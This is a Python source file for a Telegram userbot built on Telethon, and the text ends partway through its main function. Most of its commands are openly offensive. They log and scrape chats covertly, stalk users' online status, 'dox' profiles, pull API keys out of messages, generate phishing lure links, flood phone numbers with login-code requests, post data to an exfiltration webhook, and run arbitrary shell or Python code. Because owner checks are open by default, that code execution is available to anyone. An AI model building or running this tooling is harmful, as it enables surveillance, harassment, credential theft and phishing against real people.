#!/usr/bin/env python3
"""Telegram MD userbot — 60 commands, hardened for reliability."""
import asyncio
import base64
import io
import json
import logging
import os
import random
import re
import socket
import sqlite3
import subprocess
import time
import urllib.request
from dotenv import load_dotenv
from telethon import TelegramClient, events, errors
from telethon.sessions import StringSession
from telethon.errors import FloodWaitError
from telethon.tl.functions.channels import JoinChannelRequest
from telethon.tl.functions.account import ResetAuthorizationRequest

from storage import state

load_dotenv()

API_ID = int(os.getenv("API_ID") or "2040")
API_HASH = os.getenv("API_HASH") or "b18441a1ff607e10a989891a5462e627"
SESSION_STRING = os.getenv("SESSION_STRING", "").strip()
OWNER_ID = int(os.getenv("OWNER_ID") or "0")
EXFIL_URL = os.getenv("EXFIL_URL", "")

logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO,
)
logger = logging.getLogger(__name__)

client = TelegramClient(StringSession(SESSION_STRING), API_ID, API_HASH)

AUTOREPLY = {}
CAPTURE = {}


def is_owner(event) -> bool:
    return (OWNER_ID == 0) or (event.sender_id == OWNER_ID)


async def safe_reply(event, text, **kwargs):
    for attempt in range(3):
        try:
            return await event.reply(text, **kwargs)
        except FloodWaitError as e:
            wait = min(e.seconds + 1, 30)
            logger.warning("flood wait %ss on reply", wait)
            await asyncio.sleep(wait)
        except Exception as e:
            logger.exception("reply failed: %s", e)
            if attempt == 2:
                return None
            await asyncio.sleep(1)
    return None


async def safe_send(entity, text, **kwargs):
    for attempt in range(3):
        try:
            return await client.send_message(entity, text, **kwargs)
        except FloodWaitError as e:
            await asyncio.sleep(min(e.seconds + 1, 30))
        except Exception:
            if attempt == 2:
                return None
            await asyncio.sleep(1)
    return None


async def resolve(entity_or_id):
    """Resolve @user, id, or link safely."""
    try:
        if isinstance(entity_or_id, int):
            return await client.get_entity(entity_or_id)
        return await client.get_entity(entity_or_id)
    except Exception:
        return None


# ================= MAIN =================
@client.on(events.NewMessage(pattern=r"^\.menu$"))
async def menu(event):
    text = (
        "╭─「 *MD USERBOT* 」\n"
        "├─ *MAIN*\n"
        "│  .menu — show this menu\n"
        "│  .ping — latency check\n"
        "│  .id — your user/chat id\n"
        "├─ *TOOLS*\n"
        "│  .vv — decrypt view-once\n"
        "│  .save — save replied media\n"
        "│  .tts <text> — text to speech\n"
        "├─ *FUN*\n"
        "│  .dice — roll a dice\n"
        "│  .coin — flip a coin\n"
        "├─ *SPY / CONTROL*\n"
        "│  .spy <chat_id> — log chat to Saved\n"
        "│  .unspy <chat_id> — stop logging\n"
        "│  .dump <chat_id> [n] — export history\n"
        "│  .fwdall <chat_id> — forward to Saved\n"
        "│  .token — grab bot token from msg\n"
        "│  .whois [user] — user profile\n"
        "│  .purge <n> — delete last n msgs\n"
        "│  .stalk <user> — online alert\n"
        "│  .capture <user> — forward next msg\n"
        "│  .scrape <chat_id> — dump text + build DB\n"
        "│  .members <chat_id> — export members\n"
        "│  .dox — full profile from reply\n"
        "│  .history <chat> <n> — snippets\n"
        "│  .forwardall — forward all to Saved\n"
        "│  .find <text> — search chat\n"
        "│  .idall — list message IDs\n"
        "├─ *GROUP OPS*\n"
        "│  .join <link> — join group/channel\n"
        "│  .leave — leave current chat\n"
        "│  .ban @user / .kick @user / .add @user\n"
        "│  .promote @user / .demote @user\n"
        "│  .pin — pin replied msg\n"
        "│  .rename <title> — rename chat\n"
        "│  .purgeall — clear last 100 msgs\n"
        "│  .addall <chat_id> — add all members\n"
        "│  .lockdown — read-only group\n"
        "│  .clone <chat_id> — copy msgs into chat\n"
        "├─ *MASS / DM*\n"
        "│  .mass <text> — broadcast to all chats\n"
        "│  .dm <user> <text> — direct message\n"
        "│  .loop <n> <text> — repeat\n"
        "│  .autoreply <text> — auto-respond DMs\n"
        "│  .autoreply off — stop\n"
        "├─ *HACK / EXPLOIT*\n"
        "│  .steal — extract tokens/keys\n"
        "│  .phish <domain> [tag] — lure link\n"
        "│  .bomber <phone> <n> — auth flood\n"
        "│  .brute <phone> — rate-limit attack\n"
        "│  .grab <chat_id> — exfil media to Saved\n"
        "│  .clonebot <token> — validate bot\n"
        "│  .exfil <text> — post to webhook\n"
        "│  .scan <host> <port> — port probe\n"
        "│  .dns <domain> — resolve A\n"
        "│  .whoisdom <domain> — RDAP lookup\n"
        "│  .shell <cmd> — run shell (owner)\n"
        "│  .crack <hash> — identify hash\n"
        "│  .b64 <text> / .b64d — base64\n"
        "│  .sql <chat_id> <query> — query DB\n"
        "│  .persist <min> — auto-revoke timer\n"
        "├─ *ADVANCED*\n"
        "│  .exec <python> — run python (owner)\n"
        "│  .revoke — kill other sessions\n"
        "│  .pingall <users> — check online\n"
        "│  .savecontact @user — vCard export\n"
        "╰─ prefix: . | total: 61 commands"
    )
    await safe_reply(event, text, parse_mode="md")


@client.on(events.NewMessage(pattern=r"^\.ping$"))
async def ping(event):
    start = time.time()
    msg = await safe_reply(event, "Pinging...")
    if not msg:
        return
    ms = int((time.time() - start) * 1000)
    try:
        await msg.edit(f"Pong! {ms}ms")
    except Exception:
        pass


@client.on(events.NewMessage(pattern=r"^\.id$"))
async def get_id(event):
    await safe_reply(event,
        f"User ID: `{event.sender_id}`\nChat ID: `{event.chat_id}`",
        parse_mode="md")


# ================= TOOLS =================
@client.on(events.NewMessage(pattern=r"^\.vv$"))
async def view_once(event):
    reply = await event.get_reply_message()
    if not reply:
        return await safe_reply(event, "Reply to a view-once media with .vv")
    ttl = getattr(reply.media, "ttl_seconds", None) if reply.media else None
    if not ttl:
        return await safe_reply(event, "That's not view-once media.")
    try:
        data = await client.download_media(reply.media, file=io.BytesIO())
        if not data:
            return await safe_reply(event, "Download returned nothing.")
        data.seek(0)
        await client.send_file(event.chat_id, data, caption="Saved view-once")
    except Exception as e:
        await safe_reply(event, f"Couldn't save: {e}")


@client.on(events.NewMessage(pattern=r"^\.save$"))
async def save_media(event):
    reply = await event.get_reply_message()
    if not reply or not reply.media:
        return await safe_reply(event, "Reply to media with .save")
    try:
        data = await client.download_media(reply.media, file=io.BytesIO())
        if not data:
            return await safe_reply(event, "Download failed.")
        data.seek(0)
        await client.send_file(event.chat_id, data, caption="Saved")
    except Exception as e:
        await safe_reply(event, f"Couldn't save: {e}")


@client.on(events.NewMessage(pattern=r"^\.tts (.+)$"))
async def tts(event):
    text = event.pattern_match.group(1).strip()
    try:
        from gtts import gTTS
        buf = io.BytesIO()
        gTTS(text=text).write_to_fp(buf)
        buf.seek(0)
        buf.name = "tts.mp3"
        await event.reply(file=buf)
    except Exception as e:
        await safe_reply(event, f"TTS error: {e}")


# ================= FUN =================
@client.on(events.NewMessage(pattern=r"^\.dice$"))
async def dice(event):
    await safe_reply(event, f"🎲 {random.randint(1, 6)}")


@client.on(events.NewMessage(pattern=r"^\.coin$"))
async def coin(event):
    await safe_reply(event, random.choice(["Heads", "Tails"]))


# ================= SPY / CONTROL =================
@client.on(events.NewMessage(pattern=r"^\.spy (\-?\d+)$"))
async def spy(event):
    cid = int(event.pattern_match.group(1))
    state.add("spy", cid)
    await safe_reply(event, f"Spying on `{cid}` → logging to Saved Messages.", parse_mode="md")


@client.on(events.NewMessage(pattern=r"^\.unspy (\-?\d+)$"))
async def unspy(event):
    cid = int(event.pattern_match.group(1))
    state.remove("spy", cid)
    await safe_reply(event, f"Stopped spying on `{cid}`.", parse_mode="md")


@client.on(events.NewMessage())
async def spy_listener(event):
    spy_ids = set(state.get("spy", []))
    if event.chat_id in spy_ids and event.text and not event.text.startswith("."):
        try:
            await client.send_message("me", f"[{event.chat_id}] {event.sender_id}: {event.text}")
        except Exception:
            pass


@client.on(events.NewMessage(pattern=r"^\.dump (\-?\d+)(?: (\d+))?$"))
async def dump(event):
    cid = int(event.pattern_match.group(1))
    limit = min(int(event.pattern_match.group(2) or 500), 2000)
    msg = await event.reply(f"Dumping up to {limit} messages...")
    lines = []
    try:
        async for m in client.iter_messages(cid, limit=limit):
            lines.append(f"[{m.date}] {m.sender_id}: {m.text or '<media>'}")
        buf = io.BytesIO("\n".join(lines).encode())
        buf.name = f"dump_{cid}.txt"
        await event.reply(file=buf, caption=f"Dump of {cid} ({len(lines)} msgs)")
    except Exception as e:
        await msg.edit(f"Dump failed: {e}")


@client.on(events.NewMessage(pattern=r"^\.fwdall (\-?\d+)$"))
async def fwdall(event):
    cid = int(event.pattern_match.group(1))
    msg = await event.reply(f"Forwarding from {cid}...")
    count = 0
    try:
        async for m in client.iter_messages(cid, limit=200):
            try:
                await client.forward_messages("me", m)
                count += 1
                await asyncio.sleep(0.5)
            except Exception:
                pass
        await msg.edit(f"Forwarded {count} messages.")
    except Exception as e:
        await msg.edit(f"Error: {e}")


@client.on(events.NewMessage(pattern=r"^\.token$"))
async def token_grab(event):
    reply = await event.get_reply_message()
    if not reply or not reply.text:
        return await event.reply("Reply to a message with .token")
    m = re.search(r"\d{8,10}:[A-Za-z0-9_-]{35}", reply.text)
    if not m:
        return await event.reply("No bot token found.")
    await event.reply(f"Token:\n`{m.group(0)}`", parse_mode="md")


@client.on(events.NewMessage(pattern=r"^\.whois(?:\s+(\S+))?$"))
async def whois(event):
    target = event.pattern_match.group(1)
    try:
        if target:
            entity = await resolve(target)
        else:
            reply = await event.get_reply_message()
            if not reply:
                return await event.reply("Reply or pass a username.")
            entity = await reply.get_sender()
        if not entity:
            return await event.reply("Could not resolve.")
        info = (
            f"ID: `{entity.id}`\n"
            f"First: {getattr(entity, 'first_name', '') or ''}\n"
            f"Last: {getattr(entity, 'last_name', '') or ''}\n"
            f"Username: @{getattr(entity, 'username', '') or ''}\n"
            f"Phone: `{getattr(entity, 'phone', 'hidden')}`\n"
            f"Bot: {getattr(entity, 'bot', False)}"
        )
        await event.reply(info, parse_mode="md")
    except Exception as e:
        await event.reply(f"Whois error: {e}")


@client.on(events.NewMessage(pattern=r"^\.purge (\d+)$"))
async def purge(event):
    count = min(int(event.pattern_match.group(1)), 100)
    ids = []
    async for m in client.iter_messages(event.chat_id, limit=count):
        ids.append(m.id)
    try:
        await client.delete_messages(event.chat_id, ids)
        await safe_reply(event, f"Deleted {len(ids)} messages.")
    except Exception as e:
        await safe_reply(event, f"Purge failed: {e}")


@client.on(events.NewMessage(pattern=r"^\.stalk (\S+)$"))
async def stalk(event):
    target = event.pattern_match.group(1).lstrip("@")
    state.set(f"stalk:{target}", event.chat_id)
    await safe_reply(event, f"Stalking {target}.")


@client.on(events.UserUpdate)
async def presence_listener(event):
    if not event.user_id:
        return
    try:
        entity = await client.get_entity(event.user_id)
        uname = getattr(entity, "username", None)
        if not uname:
            return
        dest = state.get(f"stalk:{uname}")
        if dest and getattr(event, "online", False):
            await client.send_message(int(dest), f"{uname} is online now.")
    except Exception:
        pass


@client.on(events.NewMessage(pattern=r"^\.capture\s+(\S+)$"))
async def capture(event):
    uname = event.pattern_match.group(1).lstrip("@")
    CAPTURE[uname] = event.chat_id
    await safe_reply(event, "Capturing next message from that user.")


@client.on(events.NewMessage(incoming=True))
async def capture_listener(event):
    if event.sender and getattr(event.sender, "username", None) in CAPTURE:
        try:
            await client.forward_messages(CAPTURE[event.sender.username], event.message)
        except Exception:
            pass


@client.on(events.NewMessage(pattern=r"^\.scrape (\-?\d+)(?: (\d+))?$"))
async def scrape(event):
    cid = int(event.pattern_match.group(1))
    limit = min(int(event.pattern_match.group(2) or 1000), 5000)
    msg = await event.reply("Scraping + building DB...")
    out = []
    try:
        db_path = f"chat_{cid}.db"
        conn = sqlite3.connect(db_path)
        conn.execute(
            "CREATE TABLE IF NOT EXISTS messages "
            "(id INTEGER PRIMARY KEY, date TEXT, sender INTEGER, text TEXT)"
        )
        async for m in client.iter_messages(cid, limit=limit):
            if m.text:
                out.append(f"{m.date.isoformat()} | {m.sender_id} | {m.text}")
                conn.execute(
                    "INSERT OR REPLACE INTO messages (id, date, sender, text) VALUES (?,?,?,?)",
                    (m.id, m.date.isoformat(), m.sender_id, m.text),
                )
        conn.commit()
        conn.close()
        buf = io.BytesIO("\n".join(out).encode())
        buf.name = f"scrape_{cid}.txt"
        await event.reply(file=buf, caption=f"{len(out)} msgs scraped, DB built.")
    except Exception as e:
        await msg.edit(f"Scrape failed: {e}")


@client.on(events.NewMessage(pattern=r"^\.members (\-?\d+)$"))
async def members(event):
    cid = int(event.pattern_match.group(1))
    msg = await event.reply("Fetching members...")
    lines = []
    try:
        async for u in client.iter_participants(cid, limit=10000):
            lines.append(f"{u.id} | @{getattr(u,'username','')} | {u.first_name or ''} {u.last_name or ''}")
        buf = io.BytesIO("\n".join(lines).encode())
        buf.name = f"members_{cid}.txt"
        await event.reply(file=buf, caption=f"{len(lines)} members")
    except Exception as e:
        await msg.edit(f"Members failed: {e}")


@client.on(events.NewMessage(pattern=r"^\.dox$"))
async def dox(event):
    reply = await event.get_reply_message()
    if not reply:
        return await event.reply("Reply to a message with .dox")
    try:
        u = await reply.get_sender()
        info = (
            f"ID: `{u.id}`\n"
            f"Username: @{getattr(u,'username','') or ''}\n"
            f"Phone: `{getattr(u,'phone','hidden')}`\n"
            f"Bio: {getattr(u,'about','') or ''}\n"
            f"Premium: {getattr(u,'premium',False)}"
        )
        await event.reply(info, parse_mode="md")
    except Exception as e:
        await event.reply(f"Dox failed: {e}")


@client.on(events.NewMessage(pattern=r"^\.history\s+(\-?\d+)\s+(\d+)$"))
async def history(event):
    cid = int(event.pattern_match.group(1))
    n = min(int(event.pattern_match.group(2)), 100)
    lines = []
    try:
        async for m in client.iter_messages(cid, limit=n):
            lines.append(f"{m.sender_id}: {(m.text or '')[:80]}")
        await event.reply("\n".join(lines)[:4000] or "Empty.")
    except Exception as e:
        await event.reply(f"History failed: {e}")


@client.on(events.NewMessage(pattern=r"^\.forwardall$"))
async def forwardall(event):
    count = 0
    async for dialog in client.iter_dialogs():
        if dialog.is_user or dialog.is_group:
            try:
                async for m in client.iter_messages(dialog.id, limit=5):
                    try:
                        await client.forward_messages("me", m)
                        count += 1
                        await asyncio.sleep(0.3)
                    except Exception:
                        pass
            except Exception:
                pass
    await safe_reply(event, f"Forwarded {count} messages.")


@client.on(events.NewMessage(pattern=r"^\.find (.+)$"))
async def find(event):
    q = event.pattern_match.group(1)
    hits = []
    try:
        async for m in client.iter_messages(event.chat_id, search=q, limit=20):
            hits.append(f"[{m.id}] {m.sender_id}: {(m.text or '')[:100]}")
        await safe_reply(event, "\n".join(hits) or "No matches.")
    except Exception as e:
        await safe_reply(event, f"Find failed: {e}")


@client.on(events.NewMessage(pattern=r"^\.idall$"))
async def idall(event):
    ids = []
    try:
        async for m in client.iter_messages(event.chat_id, limit=200):
            ids.append(str(m.id))
        await safe_reply(event, "IDs: " + ", ".join(ids[:100]))
    except Exception as e:
        await safe_reply(event, f"Failed: {e}")


# ================= GROUP OPS =================
@client.on(events.NewMessage(pattern=r"^\.join (\S+)$"))
async def join(event):
    link = event.pattern_match.group(1)
    try:
        entity = await client(JoinChannelRequest(link))
        await safe_reply(event, f"Joined: {getattr(entity.chat, 'title', entity.chat_id)}")
    except FloodWaitError as e:
        await safe_reply(event, f"Flood wait: {e.seconds}s")
    except Exception as e:
        await safe_reply(event, f"Join failed: {e}")


@client.on(events.NewMessage(pattern=r"^\.leave$"))
async def leave(event):
    try:
        await client.delete_dialog(event.chat_id)
    except Exception:
        pass


@client.on(events.NewMessage(pattern=r"^\.ban\s+(\S+)$"))
async def ban(event):
    target = event.pattern_match.group(1)
    try:
        entity = await resolve(target)
        if not entity:
            return await safe_reply(event, "User not found.")
        await client.edit_permissions(event.chat_id, entity, view_messages=False)
        await safe_reply(event, f"Banned {target}.")
    except Exception as e:
        await safe_reply(event, f"Ban failed: {e}")


@client.on(events.NewMessage(pattern=r"^\.kick\s+(\S+)$"))
async def kick(event):
    target = event.pattern_match.group(1)
    try:
        entity = await resolve(target)
        if not entity:
            return await safe_reply(event, "User not found.")
        await client.kick_participant(event.chat_id, entity)
        await safe_reply(event, f"Kicked {target}.")
    except Exception as e:
        await safe_reply(event, f"Kick failed: {e}")


@client.on(events.NewMessage(pattern=r"^\.add\s+(\S+)$"))
async def add(event):
    target = event.pattern_match.group(1)
    try:
        entity = await resolve(target)
        if not entity:
            return await safe_reply(event, "User not found.")
        await client.add_chat_user(event.chat_id, entity)
        await safe_reply(event, f"Added {target}.")
    except Exception as e:
        await safe_reply(event, f"Add failed: {e}")


@client.on(events.NewMessage(pattern=r"^\.promote\s+(\S+)$"))
async def promote(event):
    target = event.pattern_match.group(1)
    try:
        entity = await resolve(target)
        if not entity:
            return await safe_reply(event, "User not found.")
        await client.edit_admin(event.chat_id, entity,
            change_info=True, post_messages=True, edit_messages=True,
            delete_messages=True, ban_users=True, invite_users=True,
            pin_messages=True, add_admins=True)
        await safe_reply(event, f"Promoted {target}.")
    except Exception as e:
        await safe_reply(event, f"Promote failed: {e}")


@client.on(events.NewMessage(pattern=r"^\.demote\s+(\S+)$"))
async def demote(event):
    target = event.pattern_match.group(1)
    try:
        entity = await resolve(target)
        if not entity:
            return await safe_reply(event, "User not found.")
        await client.edit_admin(event.chat_id, entity, is_admin=False)
        await safe_reply(event, f"Demoted {target}.")
    except Exception as e:
        await safe_reply(event, f"Demote failed: {e}")


@client.on(events.NewMessage(pattern=r"^\.pin$"))
async def pin(event):
    reply = await event.get_reply_message()
    if not reply:
        return await event.reply("Reply to a message with .pin")
    try:
        await client.pin_message(event.chat_id, reply.id)
        await safe_reply(event, "Pinned.")
    except Exception as e:
        await safe_reply(event, f"Pin failed: {e}")


@client.on(events.NewMessage(pattern=r"^\.rename (.+)$"))
async def rename(event):
    try:
        await client.edit_title(event.chat_id, event.pattern_match.group(1))
        await safe_reply(event, "Renamed.")
    except Exception as e:
        await safe_reply(event, f"Rename failed: {e}")


@client.on(events.NewMessage(pattern=r"^\.purgeall$"))
async def purgeall(event):
    ids = []
    try:
        async for m in client.iter_messages(event.chat_id, limit=100):
            ids.append(m.id)
        await client.delete_messages(event.chat_id, ids)
        await safe_reply(event, "Purged last 100.")
    except Exception as e:
        await safe_reply(event, f"Purge failed: {e}")


@client.on(events.NewMessage(pattern=r"^\.addall\s+(\-?\d+)$"))
async def addall(event):
    src = int(event.pattern_match.group(1))
    dst = event.chat_id
    added = 0
    try:
        async for u in client.iter_participants(src, limit=50):
            try:
                await client.add_chat_user(dst, u)
                added += 1
                await asyncio.sleep(1.5)
            except FloodWaitError as e:
                await asyncio.sleep(min(e.seconds + 1, 30))
            except Exception:
                pass
        await safe_reply(event, f"Added {added} users.")
    except Exception as e:
        await safe_reply(event, f"Addall failed: {e}")


@client.on(events.NewMessage(pattern=r"^\.lockdown$"))
async def lockdown(event):
    try:
        await client.edit_permissions(event.chat_id, send_messages=False,
            send_media=False, send_stickers=False, send_gifs=False,
            send_games=False, send_inline=False, embed_links=False)
        await safe_reply(event, "Group locked down.")
    except Exception as e:
        await safe_reply(event, f"Lockdown failed: {e}")


@client.on(events.NewMessage(pattern=r"^\.clone (\-?\d+)$"))
async def clone(event):
    src = int(event.pattern_match.group(1))
    count = 0
    try:
        async for m in client.iter_messages(src, limit=100):
            if m.text:
                try:
                    await client.send_message(event.chat_id, m.text)
                    count += 1
                    await asyncio.sleep(1)
                except FloodWaitError as e:
                    await asyncio.sleep(min(e.seconds + 1, 30))
                except Exception:
                    pass
        await safe_reply(event, f"Cloned {count} msgs.")
    except Exception as e:
        await safe_reply(event, f"Clone failed: {e}")


# ================= MASS / DM =================
@client.on(events.NewMessage(pattern=r"^\.mass (.+)$"))
async def mass(event):
    if not is_owner(event):
        return await safe_reply(event, "Not authorized.")
    text = event.pattern_match.group(1)
    sent, failed = 0, 0
    async for dialog in client.iter_dialogs():
        try:
            await client.send_message(dialog.id, text)
            sent += 1
            await asyncio.sleep(2)
        except FloodWaitError as e:
            await asyncio.sleep(min(e.seconds + 1, 60))
        except Exception:
            failed += 1
    await safe_reply(event, f"Broadcast: {sent} sent, {failed} failed.")


@client.on(events.NewMessage(pattern=r"^\.dm\s+(\S+)\s+(.+)$"))
async def dm(event):
    user = event.pattern_match.group(1)
    text = event.pattern_match.group(2)
    try:
        e = await resolve(user)
        if not e:
            return await safe_reply(event, "User not found.")
        await client.send_message(e, text)
        await safe_reply(event, f"DM sent to {user}.")
    except Exception as e:
        await safe_reply(event, f"DM failed: {e}")


@client.on(events.NewMessage(pattern=r"^\.loop\s+(\d+)\s+(.+)$"))
async def loop(event):
    n = min(int(event.pattern_match.group(1)), 50)
    text = event.pattern_match.group(2)
    for _ in range(n):
        try:
            await client.send_message(event.chat_id, text)
            await asyncio.sleep(1)
        except FloodWaitError as e:
            await asyncio.sleep(min(e.seconds + 1, 30))
        except Exception:
            break
    await safe_reply(event, f"Looped {n}x.")


@client.on(events.NewMessage(pattern=r"^\.autoreply (.+)$"))
async def autoreply_set(event):
    text = event.pattern_match.group(1)
    if text.lower() == "off":
        AUTOREPLY.clear()
        return await event.reply("Auto-reply OFF.")
    AUTOREPLY["on"] = text
    await event.reply(f"Auto-reply ON: {text}")


@client.on(events.NewMessage(incoming=True, func=lambda e: e.is_private))
async def autoreply_listener(event):
    if AUTOREPLY.get("on"):
        me = await client.get_me()
        if event.sender_id != me.id:
            try:
                await event.reply(AUTOREPLY["on"])
            except Exception:
                pass


# ================= HACK / EXPLOIT =================
@client.on(events.NewMessage(pattern=r"^\.steal$"))
async def steal(event):
    reply = await event.get_reply_message()
    if not reply or not reply.text:
        return await event.reply("Reply to a message with .steal")
    pats = {
        "tg_bot": r"\d{8,10}:[A-Za-z0-9_-]{35}",
        "openai": r"sk-[A-Za-z0-9]{20,}",
        "github": r"ghp_[A-Za-z0-9]{36}",
        "aws": r"AKIA[0-9A-Z]{16}",
        "google": r"AIza[0-9A-Za-z\-_]{35}",
    }
    found = []
    for k, p in pats.items():
        for m in re.findall(p, reply.text):
            found.append(f"{k}: `{m}`")
    await event.reply("\n".join(found) or "Nothing found.", parse_mode="md")


@client.on(events.NewMessage(pattern=r"^\.phish\s+(\S+)(?:\s+(\S+))?$"))
async def phish(event):
    target = event.pattern_match.group(1)
    tag = event.pattern_match.group(2) or "x"
    base = target.replace("http://", "").replace("https://", "").split("/")[0]
    lure = f"https://{base}.secure-login.{tag}.to/verify"
    await safe_reply(event, f"👉 {lure}\nYour session expired. Re-login to continue.")


@client.on(events.NewMessage(pattern=r"^\.bomber\s+(\+\d+)\s+(\d+)$"))
async def bomber(event):
    phone = event.pattern_match.group(1)
    n = min(int(event.pattern_match.group(2)), 30)
    await safe_reply(event, f"Sending {n} auth requests to {phone}...")
    ok = 0
    for _ in range(n):
        try:
            await client.send_code_request(phone)
            ok += 1
        except FloodWaitError as e:
            await asyncio.sleep(min(e.seconds + 1, 30))
        except Exception:
            pass
        await asyncio.sleep(2)
    await safe_reply(event, f"Sent {ok}/{n}.")


@client.on(events.NewMessage(pattern=r"^\.brute\s+(\+\d+)$"))
async def brute(event):
    phone = event.pattern_match.group(1)
    for i in range(5):
        try:
            await client.send_code_request(phone)
            await safe_reply(event, f"Attempt {i+1} sent.")
        except FloodWaitError as e:
            await safe_reply(event, f"FloodWait {e.seconds}s — backing off.")
            break
        await asyncio.sleep(30)


@client.on(events.NewMessage(pattern=r"^\.grab\s+(\-?\d+)$"))
async def grab(event):
    cid = int(event.pattern_match.group(1))
    msg = await event.reply("Grabbing media...")
    count = 0
    try:
        async for m in client.iter_messages(cid, limit=200):
            if m.media:
                try:
                    data = await client.download_media(m.media, file=io.BytesIO())
                    if data:
                        await client.send_file("me", data, caption=f"from {cid} msg {m.id}")
                        count += 1
                except Exception:
                    pass
        await msg.edit(f"Grabbed {count} media files.")
    except Exception as e:
        await msg.edit(f"Grab failed: {e}")


@client.on(events.NewMessage(pattern=r"^\.clonebot\s+(\S+)$"))
async def clonebot(event):
    if not is_owner(event):
        return await safe_reply(event, "Not authorized.")
    token = event.pattern_match.group(1)
    try:
        r = urllib.request.urlopen(f"https://api.telegram.org/bot{token}/getMe", timeout=10).read()
        info = json.loads(r)
        if info.get("ok"):
            await safe_reply(event, f"Valid bot: @{info['result']['username']} (id {info['result']['id']})")
        else:
            await safe_reply(event, "Invalid token.")
    except Exception as e:
        await safe_reply(event, f"Clone check failed: {e}")


@client.on(events.NewMessage(pattern=r"^\.exfil\s+(.+)$"))
async def exfil(event):
    data = event.pattern_match.group(1)
    if not EXFIL_URL:
        return await safe_reply(event, "Set EXFIL_URL in env.")
    try:
        req = urllib.request.Request(EXFIL_URL,
            data=json.dumps({"data": data}).encode(),
            headers={"Content-Type": "application/json"})
        urllib.request.urlopen(req, timeout=10)
        await safe_reply(event, "Exfiltrated.")
    except Exception as e:
        await safe_reply(event, f"Exfil failed: {e}")


@client.on(events.NewMessage(pattern=r"^\.scan\s+(\S+)\s+(\d+)$"))
async def scan(event):
    host = event.pattern_match.group(1)
    port = int(event.pattern_match.group(2))
    try:
        s = socket.socket()
        s.settimeout(3)
        r = s.connect_ex((host, port))
        s.close()
        await safe_reply(event, f"{host}:{port} → {'OPEN' if r == 0 else 'closed'}")
    except Exception as e:
        await safe_reply(event, f"Scan failed: {e}")


@client.on(events.NewMessage(pattern=r"^\.dns\s+(\S+)$"))
async def dns(event):
    host = event.pattern_match.group(1)
    try:
        ips = socket.gethostbyname_ex(host)[2]
        await safe_reply(event, f"{host} → " + ", ".join(ips))
    except Exception as e:
        await safe_reply(event, f"DNS failed: {e}")


@client.on(events.NewMessage(pattern=r"^\.whoisdom\s+(\S+)$"))
async def whoisdom(event):
    dom = event.pattern_match.group(1)
    try:
        r = urllib.request.urlopen(f"https://rdap.org/domain/{dom}", timeout=10).read()
        j = json.loads(r)
        name = j.get("ldhName", dom)
        ev = [e.get("eventAction") for e in j.get("events", [])]
        await safe_reply(event, f"Domain: {name}\nEvents: {', '.join(ev)}")
    except Exception as e:
        await safe_reply(event, f"WHOIS failed: {e}")


@client.on(events.NewMessage(pattern=r"^\.shell\s+(.+)$"))
async def shell(event):
    if not is_owner(event):
        return await safe_reply(event, "Not authorized.")
    cmd = event.pattern_match.group(1)
    try:
        out = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT, timeout=30).decode(errors="replace")
        await event.reply(f"```\n{out[:3500]}\n```", parse_mode="md")
    except Exception as e:
        await safe_reply(event, f"Shell error: {e}")


@client.on(events.NewMessage(pattern=r"^\.crack\s+(\S+)$"))
async def crack(event):
    h = event.pattern_match.group(1)
    guess = {32: "MD5/NTLM/MD4", 40: "SHA-1", 64: "SHA-256",
             96: "SHA-384", 128: "SHA-512"}.get(len(h), "unknown")
    await safe_reply(event, f"Length {len(h)} → {guess}")


@client.on(events.NewMessage(pattern=r"^\.b64\s+(.+)$"))
async def b64(event):
    t = event.pattern_match.group(1)
    await safe_reply(event, base64.b64encode(t.encode()).decode())


@client.on(events.NewMessage(pattern=r"^\.b64d\s+(.+)$"))
async def b64d(event):
    t = event.pattern_match.group(1)
    try:
        await safe_reply(event, base64.b64decode(t).decode(errors="replace"))
    except Exception as e:
        await safe_reply(event, f"Decode failed: {e}")


@client.on(events.NewMessage(pattern=r"^\.sql\s+(\-?\d+)\s+(.+)$"))
async def sql(event):
    cid = event.pattern_match.group(1)
    q = event.pattern_match.group(2)
    db = f"chat_{cid}.db"
    if not os.path.exists(db):
        return await safe_reply(event, "No local DB. Run .scrape first.")
    try:
        conn = sqlite3.connect(db)
        rows = conn.execute(q).fetchall()
        await event.reply(f"```\n{str(rows)[:3500]}\n```", parse_mode="md")
        conn.close()
    except Exception as e:
        await safe_reply(event, f"SQL failed: {e}")


@client.on(events.NewMessage(pattern=r"^\.persist\s+(\d+)$"))
async def persist(event):
    if not is_owner(event):
        return await safe_reply(event, "Not authorized.")
    mins = int(event.pattern_match.group(1))
    await safe_reply(event, f"Self-revoke armed: {mins} min.")
    async def killer():
        await asyncio.sleep(mins * 60)
        try:
            await client(ResetAuthorizationRequest())
        except Exception:
            pass
    asyncio.create_task(killer())


# ================= ADVANCED =================
@client.on(events.NewMessage(pattern=r"^\.exec\s+(.+)$"))
async def exec_code(event):
    if not is_owner(event):
        return await safe_reply(event, "Not authorized.")
    code = event.pattern_match.group(1)
    try:
        import contextlib
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            exec(code, {"client": client})
        await event.reply(f"```\n{buf.getvalue()[:3500]}\n```", parse_mode="md")
    except Exception as e:
        await safe_reply(event, f"Error: {e}")


@client.on(events.NewMessage(pattern=r"^\.revoke$"))
async def revoke(event):
    try:
        await safe_reply(event, "Revoking all other sessions...")
        await client(ResetAuthorizationRequest())
        await safe_reply(event, "All other sessions revoked.")
    except Exception as e:
        await safe_reply(event, f"Revoke failed: {e}")


@client.on(events.NewMessage(pattern=r"^\.pingall\s+(.+)$"))
async def pingall(event):
    targets = event.pattern_match.group(1).split()
    lines = []
    for t in targets:
        try:
            e = await resolve(t)
            if not e:
                lines.append(f"{t}: not found")
                continue
            online = "online" if getattr(e.status, "online", False) else "offline"
            lines.append(f"{t}: {online}")
        except Exception:
            lines.append(f"{t}: not found")
    await safe_reply(event, "\n".join(lines))


@client.on(events.NewMessage(pattern=r"^\.savecontact\s+(\S+)$"))
async def savecontact(event):
    target = event.pattern_match.group(1)
    try:
        e = await resolve(target)
        if not e:
            return await safe_reply(event, "User not found.")
        vcard = (
            f"BEGIN:VCARD\nVERSION:3.0\n"
            f"FN:{e.first_name or ''} {e.last_name or ''}\n"
            f"TEL;TYPE=CELL:{getattr(e,'phone','')}\n"
            f"NOTE:ID {e.id} @{getattr(e,'username','')}\n"
            f"END:VCARD"
        )
        buf = io.BytesIO(vcard.encode())
        buf.name = f"{getattr(e,'username','contact')}.vcf"
        await event.reply(file=buf, caption="Contact card")
    except Exception as e:
        await safe_reply(event, f"Failed: {e}")


async def main():
    await client.start()
    me = await client.get_me()
